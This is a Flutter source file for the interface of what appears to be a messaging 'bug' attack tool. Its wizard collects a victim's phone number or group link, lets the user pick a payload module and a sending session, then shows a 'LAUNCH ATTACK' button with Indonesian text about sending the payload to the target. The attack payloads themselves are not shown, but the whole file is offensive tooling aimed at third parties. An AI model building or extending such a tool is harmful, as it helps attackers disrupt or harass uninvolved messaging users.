                  duration: const Duration(milliseconds: 700),
                  curve: Curves.easeOutCubic,
                  builder: (_, value, __) {
                    return Transform.translate(
                      offset: Offset(-value * w, 0),
                      child: Row(
                        children: [
                          for (int i = 1; i <= 4; i++)
                            SizedBox(
                              width: w,
                              child: _stepperItem(i),
                            ),
                        ],
                      ),
                    );
                  },
                ),
                // Left mask
                Positioned(
                  left: 0, top: 0, bottom: 0,
                  width: w * 0.15,
                  child: IgnorePointer(
                    child: Container(
                      decoration: BoxDecoration(
                        gradient: LinearGradient(
                          begin: Alignment.centerLeft,
                          end: Alignment.centerRight,
                          colors: [_C.bgCard, Colors.transparent],
                        ),
                      ),
                    ),
                  ),
                ),
                // Right mask
                Positioned(
                  right: 0, top: 0, bottom: 0,
                  width: w * 0.15,
                  child: IgnorePointer(
                    child: Container(
                      decoration: BoxDecoration(
                        gradient: LinearGradient(
                          begin: Alignment.centerRight,
                          end: Alignment.centerLeft,
                          colors: [_C.bgCard, Colors.transparent],
                        ),
                      ),
                    ),
                  ),
                ),
              ],
            ),
          ),
        );
      },
    );
  }

  Widget _stepperItem(int step) {
    final isActive = currentStep == step;
    final isDone = currentStep > step;
    final isLastStep = step == 4;

    final iconColor = isLastStep && isActive ? _C.green :
                      isDone ? _C.green :
                      isActive ? _C.primary :
                      _C.textFaint;
    final labelColor = isLastStep && isActive ? _C.green :
                       isDone ? _C.green :
                       isActive ? _C.textWhite :
                       _C.textFaint;
    final borderColor = isLastStep && isActive ? _C.green :
                        isDone ? _C.green :
                        isActive ? _C.primary :
                        _C.borderColor;

    final icons = [
      null,
      Icons.gps_fixed,
      Icons.bug_report,
      Icons.send,
      Icons.rocket_launch,
    ];

    return Column(
      mainAxisSize: MainAxisSize.min,
      children: [
        // Icon Circle
        AnimatedBuilder(
          animation: _pulseCtrl,
          builder: (_, __) {
            final pulseScale = isActive ? 1.0 + (_pulseCtrl.value * 0.03) : 1.0;
            final glowOpacity = isActive ? (0.3 + (_pulseCtrl.value * 0.3)) : 0.0;

            return Transform.scale(
              scale: pulseScale,
              child: Container(
                width: 48, height: 48,
                decoration: BoxDecoration(
                  shape: BoxShape.circle,
                  color: isActive
                      ? (isLastStep ? _C.green.withOpacity(0.1) : _C.primary.withOpacity(0.1))
                      : _C.bgMain,
                  border: Border.all(color: borderColor, width: 2),
                  boxShadow: isActive
                      ? [BoxShadow(
                          color: (isLastStep ? _C.green : _C.primary)
                              .withOpacity(glowOpacity),
                          blurRadius: 15 + (_pulseCtrl.value * 10),
                        )]
                      : [],
                ),
                child: Stack(
                  alignment: Alignment.center,
                  children: [
                    // Default icon
                    AnimatedOpacity(
                      opacity: isDone ? 0 : 1,
                      duration: const Duration(milliseconds: 300),
                      child: Transform.scale(
                        scale: isDone ? 0 : 1,
                        child: Icon(icons[step], color: iconColor, size: 18),
                      ),
                    ),
                    // Done check icon
                    if (isDone)
                      Icon(Icons.check, color: _C.green, size: 20),
                  ],
                ),
              ),
            );
          },
        ),
        const SizedBox(height: 8),
        // Label
        AnimatedDefaultTextStyle(
          duration: const Duration(milliseconds: 300),
          style: _orbitron(size: 10, color: labelColor, weight: FontWeight.w700, spacing: 1.5),
          child: Text(['', 'TARGET', 'PAYLOAD', 'SENDER', 'READY'][step]),
        ),
      ],
    );
  }

  // ═══ PROGRESS BAR ═════════════════════════════════════════════════════
  Widget _buildProgressBar() {
    return Container(
      width: double.infinity,
      height: 3,
      decoration: BoxDecoration(
        color: _C.borderColor,
        borderRadius: BorderRadius.circular(2),
      ),
      child: AnimatedBuilder(
        animation: _progress,
        builder: (_, __) {
          return FractionallySizedBox(
            alignment: Alignment.centerLeft,
            widthFactor: _progress.value,
            child: Container(
              decoration: BoxDecoration(
                gradient: _C.progressGrad,
                borderRadius: BorderRadius.circular(2),
                boxShadow: [BoxShadow(color: _C.primary.withOpacity(0.5), blurRadius: 8)],
              ),
            ),
          );
        },
      ),
    );
  }

  // ═══ STEP BODY DISPATCHER ═════════════════════════════════════════════
  Widget _buildStepBody() {
    switch (currentStep) {
      case 1: return _buildStep1();
      case 2: return _buildStep2();
      case 3: return _buildStep3();
      case 4: return _buildStep4();
      default: return const SizedBox();
    }
  }

  // ═══ STEP 1: TARGET ═══════════════════════════════════════════════════
  Widget _buildStep1() {
    return Column(
      crossAxisAlignment: CrossAxisAlignment.start,
      children: [
        Text('> SELECT INJECTION MODE', style: _mono(size: 10, color: _C.textMuted)),
        const SizedBox(height: 8),

        // Mode Chips
        Container(
          padding: const EdgeInsets.all(4),
          decoration: BoxDecoration(
            color: Colors.black.withOpacity(0.4),
            borderRadius: BorderRadius.circular(12),
            border: Border.all(color: _C.borderColor, width: 0.5),
          ),
          child: Row(
            children: [
              _buildModeChip('NUMBER', _bugMode == 'number', () {
                setState(() { _bugMode = 'number'; targetCtrl.clear(); });
                HapticFeedback.selectionClick();
              }),
              const SizedBox(width: 4),
              _buildModeChip('GROUP', _bugMode == 'group', () {
                setState(() { _bugMode = 'group'; targetCtrl.clear(); });
                HapticFeedback.selectionClick();
              }),
            ],
          ),
        ),
        const SizedBox(height: 16),

        Text('> DESTINATION TARGET', style: _mono(size: 10, color: _C.textMuted)),
        const SizedBox(height: 8),

        // Input Box
        Container(
          decoration: BoxDecoration(
            color: Colors.black.withOpacity(0.4),
            borderRadius: BorderRadius.circular(12),
            border: Border.all(color: _C.borderColor, width: 0.8),
          ),
          child: TextField(
            controller: targetCtrl,
            keyboardType: _bugMode == 'number' ? TextInputType.phone : TextInputType.url,
            style: _mono(size: 14, color: _C.textWhite, weight: FontWeight.w600),
            cursorColor: _C.primary,
            decoration: InputDecoration(
              hintText: _bugMode == 'number'
                  ? 'destination phone number'
                  : 'group link destination',
              hintStyle: _orbitron(size: 12, color: _C.textFaint.withOpacity(0.6), weight: FontWeight.w400),
              prefixIcon: Padding(
                padding: const EdgeInsets.only(right: 10, left: 14),
                child: Icon(
                  _bugMode == 'number' ? Icons.phone_android : Icons.link,
                  color: _C.textFaint, size: 16,
                ),
              ),
              prefixIconConstraints: const BoxConstraints(minWidth: 0, minHeight: 0),
              border: InputBorder.none,
              contentPadding: const EdgeInsets.symmetric(vertical: 14),
            ),
          ),
        ),

        // Save Target Button
        _buildPrimaryButton(
          label: 'SAVE TARGET',
          icon: Icons.save_outlined,
          onTap: _saveTarget,
        ),
      ],
    );
  }

  Widget _buildModeChip(String label, bool active, VoidCallback onTap) {
    return Expanded(
      child: GestureDetector(
        onTap: onTap,
        child: AnimatedContainer(
          duration: const Duration(milliseconds: 300),
          curve: Curves.easeOutCubic,
          padding: const EdgeInsets.symmetric(vertical: 10),
          decoration: BoxDecoration(
            gradient: active
                ? LinearGradient(colors: [_C.primary.withOpacity(0.2), const Color(0xFF140005).withOpacity(0.6)])
                : null,
            borderRadius: BorderRadius.circular(8),
            border: Border.all(
              color: active ? _C.primary.withOpacity(0.4) : Colors.transparent,
              width: 1,
            ),
            boxShadow: active
                ? [BoxShadow(color: Colors.black.withOpacity(0.4), blurRadius: 12, offset: const Offset(0, 4))]
                : [],
          ),
          child: Center(
            child: Text(label,
              style: _orbitron(size: 10, color: active ? _C.textWhite : _C.textFaint, weight: FontWeight.w700, spacing: 1)),
          ),
        ),
      ),
    );
  }

  // ═══ STEP 2: PAYLOAD ══════════════════════════════════════════════════
  Widget _buildStep2() {
    return Column(
      crossAxisAlignment: CrossAxisAlignment.start,
      children: [
        Text('> SELECT PAYLOAD MODULE', style: _mono(size: 10, color: _C.textMuted)),
        const SizedBox(height: 8),

        if (widget.listBug.isEmpty)
          Container(
            padding: const EdgeInsets.symmetric(vertical: 30),
            child: Center(child: Text('NO PAYLOAD AVAILABLE',
                style: _orbitron(size: 11, color: _C.textFaint, spacing: 1))),
          )
        else
          SizedBox(
            height: 140,
            child: PageView.builder(
              controller: _bugPageCtrl,
              itemCount: widget.listBug.length,
              onPageChanged: (index) {
                setState(() => selectedBugId = widget.listBug[index]['bug_id']);
                HapticFeedback.selectionClick();
              },
              itemBuilder: (context, index) {
                final bug = widget.listBug[index];
                final isSelected = bug['bug_id'] == selectedBugId;
                return _buildBugCard(bug, isSelected);
              },
            ),
          ),

        // Page indicator dots
        if (widget.listBug.length > 1) ...[
          const SizedBox(height: 8),
          Row(
            mainAxisAlignment: MainAxisAlignment.center,
            children: List.generate(widget.listBug.length, (i) {
              final isActive = widget.listBug[i]['bug_id'] == selectedBugId;
              return AnimatedContainer(
                duration: const Duration(milliseconds: 300),
                width: isActive ? 18 : 6,
                height: 6,
                margin: const EdgeInsets.symmetric(horizontal: 3),
                decoration: BoxDecoration(
                  color: isActive ? _C.primary : _C.textFaint.withOpacity(0.3),
                  borderRadius: BorderRadius.circular(3),
                ),
              );
            }),
          ),
        ],

        // Buttons
        Row(
          children: [
            Expanded(flex: 1, child: _buildSecondaryButton(
              label: 'BACK', icon: Icons.arrow_back, onTap: () => _goToStep(1))),
            const SizedBox(width: 10),
            Expanded(flex: 2, child: _buildPrimaryButton(
              label: 'CONFIRM PAYLOAD', icon: Icons.check, onTap: _confirmPayload)),
          ],
        ),
      ],
    );
  }

  Widget _buildBugCard(Map<String, dynamic> bug, bool isSelected) {
    return GestureDetector(
      onTap: () {
        setState(() => selectedBugId = bug['bug_id']);
        HapticFeedback.selectionClick();
      },
      child: AnimatedContainer(
        duration: const Duration(milliseconds: 300),
        curve: Curves.easeOutCubic,
        margin: const EdgeInsets.symmetric(horizontal: 4),
        padding: const EdgeInsets.all(16),
        decoration: BoxDecoration(
          gradient: isSelected
              ? LinearGradient(colors: [_C.primary.withOpacity(0.08), _C.bgCard.withOpacity(0.6)])
              : null,
          color: isSelected ? null : Colors.black.withOpacity(0.3),
          borderRadius: BorderRadius.circular(14),
          border: Border.all(
            color: isSelected ? _C.primary.withOpacity(0.5) : _C.borderColor,
            width: isSelected ? 1.2 : 0.5,
          ),
          boxShadow: isSelected
              ? [BoxShadow(color: Colors.black.withOpacity(0.4), blurRadius: 16, offset: const Offset(0, 4))]
              : [],
        ),
        child: Stack(
          children: [
            // Info button
            Positioned(
              top: 0, right: 0,
              child: GestureDetector(
                onTap: () => _showPayloadInfoModal(bug),
                child: Container(
                  width: 24, height: 24,
                  decoration: BoxDecoration(
                    shape: BoxShape.circle,
                    color: Colors.white.withOpacity(0.05),
                    border: Border.all(color: _C.borderColor, width: 1),
                  ),
                  child: Icon(Icons.info, color: _C.textMuted, size: 10),
                ),
              ),
            ),

            Column(
              crossAxisAlignment: CrossAxisAlignment.start,
              children: [
                Row(
                  children: [
                    // Check circle
                    AnimatedContainer(
                      duration: const Duration(milliseconds: 300),
                      width: 20, height: 20,
                      decoration: BoxDecoration(
                        shape: BoxShape.circle,
                        color: isSelected ? _C.primary : Colors.transparent,
                        border: Border.all(
                          color: isSelected ? _C.primary : _C.textFaint.withOpacity(0.5),
                          width: 1,
                        ),
                        boxShadow: isSelected
                            ? [BoxShadow(color: _C.primary.withOpacity(0.5), blurRadius: 8)]
                            : [],
                      ),
                      child: isSelected
                          ? const Icon(Icons.check, color: Colors.white, size: 11)
                          : null,
                    ),
                    const SizedBox(width: 10),
                    Expanded(
                      child: Text(bug['bug_name'] ?? 'Unknown',
                        style: _orbitron(
                          size: 13,
                          color: isSelected ? _C.textWhite : _C.textMuted,
                          weight: FontWeight.w700,
                          spacing: 0.5,
                        ),
                        maxLines: 1,
                        overflow: TextOverflow.ellipsis,
                      ),
                    ),
                  ],
                ),
                const SizedBox(height: 10),
                Text('ID: ${bug['bug_id'] ?? '-'}',
                  style: _mono(size: 10, color: _C.textFaint)),
                if (isSelected) ...[
                  const SizedBox(height: 8),
                  Container(
                    padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 3),
                    decoration: BoxDecoration(
                      color: _C.primary.withOpacity(0.15),
                      borderRadius: BorderRadius.circular(4),
                      border: Border.all(color: _C.primary.withOpacity(0.4), width: 0.5),
                    ),
                    child: Text('SELECTED',
                      style: _orbitron(size: 8, color: _C.primary, weight: FontWeight.w800, spacing: 1)),
                  ),
                ],
              ],
            ),
          ],
        ),
      ),
    );
  }

  // ═══ STEP 3: SENDER ═══════════════════════════════════════════════════
  Widget _buildStep3() {
    return Column(
      crossAxisAlignment: CrossAxisAlignment.start,
      children: [
        Text('> SELECT ROUTING SENDER', style: _mono(size: 10, color: _C.textMuted)),
        const SizedBox(height: 8),

        Row(
          children: [
            Expanded(
              child: _buildSenderOption(
                label: 'PRIVATE',
                icon: FontAwesomeIcons.userSecret,
                active: _senderType == 'private',
                subtitle: 'My Session',
                onTap: () {
                  setState(() => _senderType = 'private');
                  HapticFeedback.selectionClick();
                },
              ),
            ),
            const SizedBox(width: 10),
            Expanded(
              child: _buildSenderOption(
                label: 'GLOBAL',
                icon: FontAwesomeIcons.globe,
                active: _senderType == 'global',
                subtitle: _isLoadingSenders ? '...' : '${_globalSenders.length} Active',
                onTap: () {
                  if (!canAccessGlobalSender) {
                    _showAlertModal('LOCKED', 'Fitur ini khusus Developer/Admin.');
                    return;
                  }
                  setState(() => _senderType = 'global');
                  _loadGlobalSenders();
                  HapticFeedback.selectionClick();
                },
              ),
            ),
          ],
        ),

        Row(
          children: [
            Expanded(flex: 1, child: _buildSecondaryButton(
              label: 'BACK', icon: Icons.arrow_back, onTap: () => _goToStep(2))),
            const SizedBox(width: 10),
            Expanded(flex: 2, child: _buildPrimaryButton(
              label: 'DEPLOY', icon: Icons.hub, onTap: _confirmSender)),
          ],
        ),
      ],
    );
  }

  Widget _buildSenderOption({
    required String label,
    required IconData icon,
    required bool active,
    required String subtitle,
    required VoidCallback onTap,
  }) {
    return GestureDetector(
      onTap: onTap,
      child: AnimatedContainer(
        duration: const Duration(milliseconds: 300),
        curve: Curves.easeOutCubic,
        padding: const EdgeInsets.symmetric(vertical: 14, horizontal: 12),
        decoration: BoxDecoration(
          gradient: active
              ? LinearGradient(colors: [_C.primary.withOpacity(0.12), _C.bgCard.withOpacity(0.6)])
              : null,
          color: active ? null : Colors.black.withOpacity(0.3),
          borderRadius: BorderRadius.circular(12),
          border: Border.all(
            color: active ? _C.primary.withOpacity(0.4) : _C.borderColor,
            width: active ? 1 : 0.5,
          ),
          boxShadow: active
              ? [BoxShadow(color: Colors.black.withOpacity(0.3), blurRadius: 12, offset: const Offset(0, 4))]
              : [],
        ),
        child: Column(
          children: [
            Row(
              mainAxisAlignment: MainAxisAlignment.center,
              children: [
                Icon(icon, color: active ? _C.primary : _C.textFaint, size: 16),
                const SizedBox(width: 6),
                Text(label,
                  style: _orbitron(size: 11, color: active ? _C.textWhite : _C.textFaint, weight: FontWeight.w800, spacing: 1)),
              ],
            ),
            const SizedBox(height: 6),
            // Check circle
            AnimatedContainer(
              duration: const Duration(milliseconds: 200),
              width: 18, height: 18,
              decoration: BoxDecoration(
                shape: BoxShape.circle,
                color: active ? _C.primary : Colors.transparent,
                border: Border.all(
                  color: active ? _C.primary : _C.textFaint.withOpacity(0.5),
                  width: 1,
                ),
                boxShadow: active
                    ? [BoxShadow(color: _C.primary.withOpacity(0.5), blurRadius: 8)]
                    : [],
              ),
              child: active
                  ? const Icon(Icons.check, color: Colors.white, size: 10)
                  : null,
            ),
            const SizedBox(height: 5),
            Text(subtitle, style: _mono(size: 9, color: _C.textFaint)),
          ],
        ),
      ),
    );
  }

  // ═══ STEP 4: READY ════════════════════════════════════════════════════
  Widget _buildStep4() {
    final bugName = widget.listBug.firstWhere(
      (b) => b['bug_id'] == selectedBugId,
      orElse: () => {'bug_name': '-'},
    )['bug_name'];

    return Column(
      children: [
        // Success Circle
        TweenAnimationBuilder<double>(
          tween: Tween(begin: 0, end: 1),
          duration: const Duration(milliseconds: 500),
          curve: Curves.elasticOut,
          builder: (_, value, __) {
            return Transform.scale(
              scale: value,
              child: Container(
                width: 64, height: 64,
                decoration: BoxDecoration(
                  shape: BoxShape.circle,
                  color: _C.green.withOpacity(0.1),
                  border: Border.all(color: _C.green, width: 2),
                  boxShadow: [BoxShadow(color: _C.green.withOpacity(0.3), blurRadius: 20)],
                ),
                child: Icon(Icons.check, color: _C.green, size: 28),
              ),
            );
          },
        ),
        const SizedBox(height: 16),
        Text('ALL REQUIREMENTS MET', style: _orbitron(size: 14, weight: FontWeight.w800)),
        const SizedBox(height: 4),
        Text('Configuration is complete. Ready to launch attack.',
          style: _orbitron(size: 11, color: _C.textMuted, weight: FontWeight.w400),
          textAlign: TextAlign.center),
        const SizedBox(height: 20),

        // Summary Box
        Container(
          width: double.infinity,
          padding: const EdgeInsets.all(12),
          decoration: BoxDecoration(
            color: Colors.black.withOpacity(0.3),
            borderRadius: BorderRadius.circular(10),
            border: Border.all(color: _C.borderColor, width: 1, style: BorderStyle.solid),
          ),
          child: Column(
            children: [
              _summaryRow('Target Type', _bugMode.toUpperCase()),
              const SizedBox(height: 8),
              _summaryRow('Destination', targetCtrl.text.trim().isNotEmpty ? targetCtrl.text.trim() : '-'),
              const SizedBox(height: 8),
              _summaryRow('Payload', bugName ?? '-'),
              const SizedBox(height: 8),
              _summaryRow('Sender', _senderType.toUpperCase()),
            ],
          ),
        ),
        const SizedBox(height: 16),

        // Edit Config Button
        _buildSecondaryButton(
          label: 'EDIT CONFIG',
          icon: Icons.edit,
          onTap: _resetWizard,
        ),
      ],
    );
  }

  Widget _summaryRow(String label, String value) {
    return Row(
      mainAxisAlignment: MainAxisAlignment.spaceBetween,
      children: [
        Text(label, style: _mono(size: 11, color: _C.textFaint)),
        Flexible(
          child: Text(value,
            style: _orbitron(size: 11, color: _C.textWhite, weight: FontWeight.w600),
            textAlign: TextAlign.right,
            overflow: TextOverflow.ellipsis,
            maxLines: 1,
          ),
        ),
      ],
    );
  }

  // ═══ FINGERPRINT SCANNER ══════════════════════════════════════════════
  // ═══ LAUNCH BUTTON (replaces fingerprint hold) ══════════════════════
  Widget _buildFingerprintScanner() {
    return Padding(
      padding: const EdgeInsets.symmetric(horizontal: 16),
      child: Column(
        mainAxisSize: MainAxisSize.min,
        children: [
          // Big launch button
          GestureDetector(
            onTap: () {
              if (!_isSending) {
                HapticFeedback.heavyImpact();
                _launchAttack();
              }
            },
            child: Container(
              width: double.infinity,
              height: 56,
              decoration: BoxDecoration(
                gradient: _C.primaryGrad,
                borderRadius: BorderRadius.circular(12),
                border: Border.all(color: _C.primary, width: 1.5),
                boxShadow: [
                  BoxShadow(
                    color: _C.primary.withOpacity(0.4),
                    blurRadius: 20,
                    offset: const Offset(0, 6),
                  ),
                ],
              ),
              child: Stack(
                alignment: Alignment.center,
                children: [
                  // Animated pulse glow when idle
                  if (!_isSending)
                    Positioned.fill(
                      child: Container(
                        decoration: BoxDecoration(
                          borderRadius: BorderRadius.circular(12),
                          gradient: LinearGradient(
                            colors: [
                              _C.primary.withOpacity(0.0),
                              _C.primary.withOpacity(0.15),
                              _C.primary.withOpacity(0.0),
                            ],
                            begin: Alignment.centerLeft,
                            end: Alignment.centerRight,
                          ),
                        ),
                      ),
                    ),
                  // Button content
                  Row(
                    mainAxisAlignment: MainAxisAlignment.center,
                    children: [
                      if (_isSending)
                        const SizedBox(
                          width: 18, height: 18,
                          child: CircularProgressIndicator(
                            strokeWidth: 2.5,
                            valueColor: AlwaysStoppedAnimation(_C.textWhite),
                          ),
                        )
                      else
                        const Icon(Icons.rocket_launch, color: _C.textWhite, size: 20),
                      const SizedBox(width: 10),
                      Text(
                        _isSending ? 'LAUNCHING...' : 'LAUNCH ATTACK',
                        style: _orbitron(
                          size: 14,
                          color: _C.textWhite,
                          weight: FontWeight.w800,
                          spacing: 2,
                        ),
                      ),
                    ],
                  ),
                ],
              ),
            ),
          ),
          const SizedBox(height: 12),
          // Helper text
          Text(
            _isSending
                ? 'Sedang mengirim payload ke target...'
                : 'Tekan tombol untuk meluncurkan serangan',
            style: _mono(size: 10, color: _C.textMuted, spacing: 1),
          ),
        ],
      ),
    );
  }

  // ═══ BUTTON BUILDERS ══════════════════════════════════════════════════
  Widget _buildPrimaryButton({
    required String label,
    required IconData icon,
    required VoidCallback onTap,
  }) {
    return _WizButton(
      label: label,
      icon: icon,
      gradient: _C.primaryGrad,
      borderColor: _C.primary.withOpacity(0.5),
      textColor: Colors.white,
      onTap: onTap,
    );
  }

  Widget _buildSecondaryButton({
    required String label,
    required IconData icon,
    required VoidCallback onTap,
  }) {
    return _WizButton(
      label: label,
      icon: icon,
      gradient: null,
      borderColor: _C.borderColor,
      textColor: _C.textMuted,
      onTap: onTap,
    );
  }

  Widget _buildModalButton({
    required String label,
    required Gradient gradient,
    required VoidCallback onTap,
  }) {
    return _WizButton(
      label: label,
      icon: null,
      gradient: gradient,
      borderColor: Colors.transparent,
      textColor: Colors.white,
      onTap: onTap,
      height: 44,
    );
  }
}

// ═══ CUSTOM WIZ BUTTON ═══════════════════════════════════════════════════
class _WizButton extends StatefulWidget {
  final String label;
  final IconData? icon;
  final Gradient? gradient;
  final Color borderColor;
  final Color textColor;
  final VoidCallback onTap;
  final double height;

  const _WizButton({
    required this.label,
    this.icon,
    this.gradient,
    required this.borderColor,
    required this.textColor,
    required this.onTap,
    this.height = 44,
  });

  @override
  State<_WizButton> createState() => _WizButtonState();
}

class _WizButtonState extends State<_WizButton> with SingleTickerProviderStateMixin {
  bool _down = false;
  late AnimationController _scaleCtrl;

  @override
  void initState() {
    super.initState();
    _scaleCtrl = AnimationController(
      vsync: this,
      duration: const Duration(milliseconds: 100),
    );
  }

  @override
  void dispose() {
    _scaleCtrl.dispose();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    return GestureDetector(
      onTapDown: (_) {
        setState(() => _down = true);
        _scaleCtrl.forward();
      },
      onTapUp: (_) {
        setState(() => _down = false);
        _scaleCtrl.reverse();
        widget.onTap();
      },
      onTapCancel: () {
        setState(() => _down = false);
        _scaleCtrl.reverse();
      },
      child: AnimatedScale(
        scale: _down ? 0.97 : 1.0,
        duration: const Duration(milliseconds: 100),
        child: Container(
          width: double.infinity,
          height: widget.height,
          margin: const EdgeInsets.only(top: 16),
          decoration: BoxDecoration(
            gradient: widget.gradient,
            color: widget.gradient == null ? Colors.white.withOpacity(0.05) : null,
            borderRadius: BorderRadius.circular(10),
            border: Border.all(color: widget.borderColor, width: 1),
            boxShadow: widget.gradient != null && !_down
                ? [BoxShadow(color: _C.primary.withOpacity(0.2), blurRadius: 12, offset: const Offset(0, 4))]
                : [],
          ),
          child: Row(
            mainAxisAlignment: MainAxisAlignment.center,
            children: [
              if (widget.icon != null) ...[
                Icon(widget.icon, color: widget.textColor, size: 14),
                const SizedBox(width: 8),
              ],
              Text(widget.label,
                style: _orbitron(size: 12, color: widget.textColor, weight: FontWeight.w800, spacing: 1)),
            ],
          ),
        ),
      ),
    );
  }
}

// ═══ DIAMOND PATTERN PAINTER ════════════════════════════════════════════
class _DiamondPatternPainter extends CustomPainter {
  @override
  void paint(Canvas canvas, Size size) {
    const cellSize = 150.0;

    for (double x = 0; x < size.width + cellSize; x += cellSize) {
      for (double y = 0; y < size.height + cellSize; y += cellSize) {
        // Outer diamond
        final outerPaint = Paint()
          ..style = PaintingStyle.stroke
          ..strokeWidth = 1.2
          ..color = const Color(0xFFFF1744).withOpacity(0.30);
        final outerPath = Path()
          ..moveTo(x, y - cellSize / 2)
          ..lineTo(x + cellSize / 2, y)
          ..lineTo(x, y + cellSize / 2)
          ..lineTo(x - cellSize / 2, y)
          ..close();
        canvas.drawPath(outerPath, outerPaint);

        // Inner diamond
        final innerPaint = Paint()
          ..style = PaintingStyle.stroke
          ..strokeWidth = 1.2
          ..color = const Color(0xFF8B0000).withOpacity(0.40);
        final innerSize = cellSize * 0.4;
        final innerPath = Path()
          ..moveTo(x, y - innerSize)
          ..lineTo(x + innerSize, y)
          ..lineTo(x, y + innerSize)
          ..lineTo(x - innerSize, y)
          ..close();
        canvas.drawPath(innerPath, innerPaint);

        // Cross lines
        final crossPaint = Paint()
          ..style = PaintingStyle.stroke
          ..strokeWidth = 1.2
          ..color = const Color(0xFFFF5252).withOpacity(0.25);
        canvas.drawLine(Offset(x, y - innerSize), Offset(x, y + innerSize), crossPaint);
        canvas.drawLine(Offset(x - innerSize, y), Offset(x + innerSize, y), crossPaint);
      }
    }
  }

  @override
  bool shouldRepaint(covariant CustomPainter oldDelegate) => false;
}

// ═══ FINGERPRINT RING PAINTER ═══════════════════════════════════════════
class _FingerprintRingPainter extends CustomPainter {
  final double progress;
  final bool isHolding;
  final bool isLoading;

  _FingerprintRingPainter({
    required this.progress,
    required this.isHolding,
    required this.isLoading,
  });

  @override
  void paint(Canvas canvas, Size size) {
    final center = Offset(size.width / 2, size.height / 2);
    final radius = size.width / 2 - 4;

    // Background ring
    final bgPaint = Paint()
      ..style = PaintingStyle.stroke
      ..strokeWidth = 4
      ..color = _C.borderColor;
    canvas.drawCircle(center, radius, bgPaint);

    // Progress fill ring
    if (progress > 0) {
      final fillPaint = Paint()
        ..style = PaintingStyle.stroke
        ..strokeWidth = 4
        ..strokeCap = StrokeCap.round
        ..color = _C.primary
        ..maskFilter = MaskFilter.blur(BlurStyle.inner, 0);

      // Glow effect
      if (isHolding || isLoading) {
        final glowPaint = Paint()
          ..style = PaintingStyle.stroke
          ..strokeWidth = 8
          ..strokeCap = StrokeCap.round
          ..color = _C.primary.withOpacity(0.3);
        canvas.drawArc(
          Rect.fromCircle(center: center, radius: radius),
          -math.pi / 2,
          2 * math.pi * progress,
          false,
          glowPaint,
        );
      }

      canvas.drawArc(
        Rect.fromCircle(center: center, radius: radius),
        -math.pi / 2,
        2 * math.pi * progress,
        false,
        fillPaint,
      );
    }
  }

  @override
  bool shouldRepaint(covariant _FingerprintRingPainter old) =>
      old.progress != progress || old.isHolding != isHolding || old.isLoading != isLoading;
}

// ═══ RADAR PULSE PAINTER ════════════════════════════════════════════════
class _RadarPulsePainter extends CustomPainter {
  final double t;
  _RadarPulsePainter(this.t);

  @override
  void paint(Canvas canvas, Size size) {
    final center = Offset(size.width / 2, size.height / 2);
    final baseRadius = 40.0;
    final ringRadius = baseRadius + (t * 30);
    final opacity = (1 - t) * 0.8;

    final paint = Paint()
      ..style = PaintingStyle.stroke
      ..strokeWidth = 2
      ..color = _C.green.withOpacity(opacity);
    canvas.drawCircle(center, ringRadius, paint);
  }

  @override
  bool shouldRepaint(covariant _RadarPulsePainter old) => old.t != t;
}

// ═══ DOTS LOADER ════════════════════════════════════════════════════════
class _DotsLoader extends StatefulWidget {
  const _DotsLoader();

  @override
  State<_DotsLoader> createState() => _DotsLoaderState();
}

class _DotsLoaderState extends State<_DotsLoader> with SingleTickerProviderStateMixin {
  late AnimationController _c;

  @override
  void initState() {
    super.initState();
    _c = AnimationController(
      vsync: this,
      duration: const Duration(milliseconds: 1200),
    )..repeat();
  }

  @override
  void dispose() {
    _c.dispose();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    return AnimatedBuilder(
      animation: _c,
      builder: (_, __) => Row(
        mainAxisSize: MainAxisSize.min,
        children: List.generate(3, (i) {
          final t = ((_c.value - i / 3) % 1.0).clamp(0.0, 1.0);
          final s = math.sin(t * math.pi);
          return Padding(
            padding: const EdgeInsets.symmetric(horizontal: 5),
            child: Transform.scale(
              scale: 0.5 + s * 0.5,
              child: Container(
                width: 10, height: 10,
                decoration: BoxDecoration(
                  shape: BoxShape.circle,
                  color: _C.primary.withOpacity(0.4 + s * 0.6),
                ),
              ),
            ),
          );
        }),
      ),
    );
  }
}